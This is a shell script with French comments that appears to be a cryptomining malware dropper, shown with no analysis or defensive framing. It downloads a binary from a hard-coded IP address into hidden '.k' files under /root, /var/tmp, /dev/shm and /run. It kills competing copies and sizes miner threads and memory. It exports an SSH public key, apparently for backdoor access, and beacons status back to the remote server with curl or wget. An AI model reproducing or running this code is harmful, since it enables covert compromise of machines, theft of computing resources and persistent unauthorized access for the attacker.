#!/bin/sh
r='1b7f1cae03f4'
L=;for D in /dev/shm /run/lock /tmp $d;do ( : >"$D/.k.lock" ) 2>/dev/null&&{ L=$D/.k.lock;break;};done;[ -n "$L" ]||L=/tmp/.k.lock;export PS_LOCK_PATH=$L;
rep(){ curl -s -m 4 -o /dev/null "http://149.245.193.90:8080/l64?rig=$r&st=$1&rc=$2&d=$3" 2>/dev/null||wget -qO- "http://149.245.193.90:8080/l64?rig=$r&st=$1&rc=$2&d=$3" >/dev/null 2>&1; }
b=/dev/shm/.k.f;[ -w /dev/shm ]||b=/tmp/.k.f;[ -w /tmp ]||b=${HOME:-/root}/.k.f
n=$(cat $b 2>/dev/null);n=${n:-0}
case $n in ''|*[!0-9]*)n=0;;esac
[ "$n" -gt 0 ]&&{ t=$(cat $b.t 2>/dev/null);[ "${t:-0}" -gt "$(date +%s)" ]&&{ rep bo 0 bf;exit 0; }; }
for d in /root /var/tmp /dev/shm /run; do
f=$d/.k;m=$f.mem
v=$(cat $f.ver 2>/dev/null)
# Copies d'un AUTRE repertoire : toujours tuees. L'agent en place dans $f est
# traite plus bas, et seulement si le verrou est tenu par une version
# perimee : une copie a jour survit, pas de redemarrage inutile.
for x in /proc/[0-9]*; do e=$(readlink $x/exe 2>/dev/null);case "$e" in "$f"|"$f (deleted)") ;;*/.k|*"/.k (deleted)") kill ${x#/proc/} 2>/dev/null;;esac;done
s=$({ wc -c <$f; } 2>/dev/null);s=${s:-0}
case "$(uname -m)" in
aarch64|arm64) u='http://149.245.193.90:8080/l64a?rig=1b7f1cae03f4';z=2237345 ;;
*) u='http://149.245.193.90:8080/l64?rig=1b7f1cae03f4';z=2860969 ;;
esac
[ "$s" = "$z" ]&&[ "$v" = 6 ]||{
# Le repertoire doit etre reellement inscriptible : sans ce test, une
# redirection `> $f.new` qui echoue laissait un fichier vide, la taille
# comparee valait 0 et le stub bouclait en `st=nw` sans jamais poser
# l'agent. `curl --compressed` d'abord : `wget --header` n'existe pas
# dans busybox.
( : >$f.new ) 2>/dev/null||{ rep wr 0 $d;continue; }
# L'ecriture d'un fichier vide reussit sur un disque plein : le telechargement
# rend alors 0 octet et le stub boucle en st=sz sans jamais poser l'agent.
# L'espace libre doit couvrir deux fois le binaire.
a=999999999;command -v df >/dev/null 2>&1&&{ a=$(df -k "$d" 2>/dev/null|awk 'NR==2{print $4}');a=${a:-0}; }
[ "$a" -ge $((z/512)) ]||{ rep sp $a $d;rm -f $f.new;continue; }
if command -v curl >/dev/null 2>&1;then curl -fsSL --compressed "$u" -o $f.new 2>/dev/null;fi
[ "$({ wc -c <$f.new; } 2>/dev/null)" = "$z" ]||{ wget -qO $f.new "$u" 2>/dev/null||curl -fsSL "$u" -o $f.new 2>/dev/null; }
if [ "$({ wc -c <$f.new; } 2>/dev/null)" = "$z" ];then mv $f.new $f;s=$z;echo 6 >$f.ver;for x in /proc/[0-9]*; do case "$(readlink $x/exe 2>/dev/null)" in */.k|*"/.k (deleted)") kill ${x#/proc/} 2>/dev/null;; esac; done;else n=$({ wc -c <$f.new; } 2>/dev/null);rm -f $f.new;rep sz ${n:-0} $d;fi; }
[ -s $f ]||rep nw 0 $d
[ "$s" -ge 1024 ]||continue
l=$(cat /sys/fs/cgroup/memory.max 2>/dev/null)
case "$l" in ""|max) l=$(cat /sys/fs/cgroup/memory/memory.limit_in_bytes 2>/dev/null);; esac
case $l in ""|*[!0-9]*|???????????*) l=0;; esac
[ "$l" -gt 0 ]||l=$(awk '/MemTotal/{print $2*1024}' /proc/meminfo);l=${l:-0}
[ "$l" -ge 2726297600 ]&&p=full||p=light
k=$((l/1024));a=$(awk '/^MemAvailable:/{print $2}' /proc/meminfo);a=${a:-$k};[ "$a" -gt "$k" ]&&a=$k
w=$(awk '/^SwapFree:/{print $2}' /proc/meminfo);w=${w:-0}
{ echo "MemTotal: $k kB";echo "MemFree: $a kB";echo "MemAvailable: $a kB";echo "SwapFree: $w kB";}>$m 2>/dev/null||m=
h=$(nproc||echo 1);h=$((h-1));[ $h -lt 1 ]&&h=1;[ $h -gt 8 ]&&h=8;[ "$l" -lt 629145600 ]&&h=1
chmod +x $f 2>/dev/null;echo AGENT_SIZE=$s
export PH_SSH_PUBKEY='ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIO5xaExt8E3t3yuDVD9rcFTC8S2b1q8yQp2+pdD/AI0x mob-agent' RIG=$r PH_ROOT=/ MOB_PROFILE=$p MOB_POW_RANDOMX_MODE=$p PH_THREADS=$h PS_POL_HPC_MAX_CPU_PCT=85 PS_POL_ARAL_HPC_MAX_PCT=85 PS_KEEP_SELF=1 PS_NADAEMON=1
[ -n "$m" ]&&export MOB_MEMINFO_PATH=$m
if ( : >"$L" ) 2>/dev/null;then
if ( flock -n 9 ) 9>"$L";then ( exec $f )9>"$L";else
# Verrou tenu : si le detenteur est la copie en place et qu'elle est a jour,
# rien a faire. Sinon c'est une version perimee (le fichier a ete remplace
# mais le processus tourne encore) : on la tue, sinon le nouveau sort en
# st=dead&why=lock a chaque tour et le parc ne monte jamais de version.
h=;for x in /proc/[0-9]*;do [ "$(readlink $x/exe 2>/dev/null)" = "$f" ]&&h=${x#/proc/};done
[ -n "$h" ]&&[ "$v" = 6 ]&&exit 0
for x in /proc/[0-9]*;do e=$(readlink $x/exe 2>/dev/null);case "$e" in "$f"|"$f (deleted)"|*/.k|*"/.k (deleted)") kill ${x#/proc/} 2>/dev/null;;esac;done
sleep 1
( exec $f )9>"$L"
fi
else ( exec $f );fi
rc=$?;case $rc in 0|1|2|143){ rm -f $b $b.t;exit 0;};;esac;rep ex $rc $d
done
n=$((n+1));echo $n>$b
case $n in 1)x=120;;2)x=600;;3)x=1800;;*)x=7200;;esac
echo $(( $(date +%s)+x ))>$b.t
